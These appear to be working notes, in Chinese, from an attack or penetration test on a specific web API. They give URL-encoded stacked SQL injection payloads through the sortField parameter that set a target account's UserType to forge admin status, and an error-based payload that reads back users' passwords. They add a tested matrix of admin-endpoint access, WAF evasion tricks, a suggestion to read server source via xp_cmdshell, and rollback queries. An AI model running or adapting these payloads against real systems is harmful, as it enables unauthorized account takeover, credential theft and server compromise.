# keledge apiphp：堆叠注入写 UserType=1（身份铸造）+ 管理面 Code35 判据矩阵（negative: UT=1 不充分）

## 写入原语（免鉴权，sortField 堆叠，禁逗号）
```
GET /v1/api/organization-eba/list?deviceToken=11111111-1111-1111-1111-111111111111&ps=1&cp=1
  &sortField=<urlenc("Id ASC; UPDATE [UserInfo] SET UserType=1 WHERE Id=<目标Id> -- ")>&SortType=x
# error-based 读回（22018，连接符用 %2B，禁逗号）
sortField=<urlenc("CASE WHEN (1=2) THEN Id ELSE CAST((SELECT ISNULL(NickName,'~')+'|'+CAST(UserType AS varchar(5))+'|'+ISNULL(Password,'~') FROM [UserInfo] WHERE Id=<目标Id>) AS int) END; -- ")>
```

## 登录门 type 分支 = f(UserType)（2026-11-12 实测修正）
- UT=1 账号（445791915，白名单不在册）：type=3 → Code22；type=1 → Code200 登录成功返回 UserType=1。
- UT=3 账号（3890506）：type=1 → Code22；type=5 → Code200（finding#221）。
- **结论：登录 type 门随 UserType 切换（UT=1→{1,2}，UT=3→{3..9}），与白名单在册与否无关**；AccessToken 是账号级稳定列值，改 UserType 前签发的 token 改后仍可用。

## 管理面充分性矩阵（全部实测，别再假设 UT=1 即通行）
| 会话状态（445791915） | user/list?isAdmin=1 | user-role/list | role/list | user-role/update | user-white/create | user/detail?id=9999 |
|---|---|---|---|---|---|---|
| UT=1（裸） | Code35 | Code35 | Code35 | Code35 | Code22 | 200=自身 |
| UT=1 + 白名单在册 | Code35 | - | - | Code35 | - | - |
| UT=1 + RegisterSource='可知平台注册' | Code35 | - | - | - | - | - |
| weihl123（UT=1，可用） | 200 RC=1636 | 200 | 200 | 200 | 200 | 200 任意 id |

已排除：UserType、白名单在册、RegisterSource、OrganizationId(163676997 同)/State/IsUnified/SocialStatus/LoginTimes（行字段全同）、UserRole（两者均 RC=0）。
未排除候选：UserWhite 记录内容/条数（weihl123 名下多行；COUNT(*) 的 * 被 WAF 404）、device 表绑定（weihl123 名下 1365 条 vs 目标未测；device/bind 写入无回滚 API 慎动）、Id/NickName 代码级硬编码（呼应 admin(9999) 特例）→ 需源码核对（yii2-debug 路径 /kingchannels/project/kezhi/php/kezhi_php_api/，xp_cmdshell 可 type 读文件）。

## 行为细节
- user/detail 对无权会话把 id 参数忽略、返回会话自身（Code200）——不能据此误判 IDOR 对该会话成立。
- sortField 里 `*`（COUNT(*)）触发 WAF 404；点号被按 table.column 括号化拆段（finding#6595）。

## 回滚模板
```
UPDATE [UserInfo] SET UserType=<原值> WHERE Id=<目标Id> -- 
POST /v1/api/user-white/delete  accessToken=...&deviceToken=...&userId=<目标Id>   # 生效参数=userId
POST /v1/api/user-role/update   ...&userId=<目标Id>&roleIds=                       # 空串=解绑
```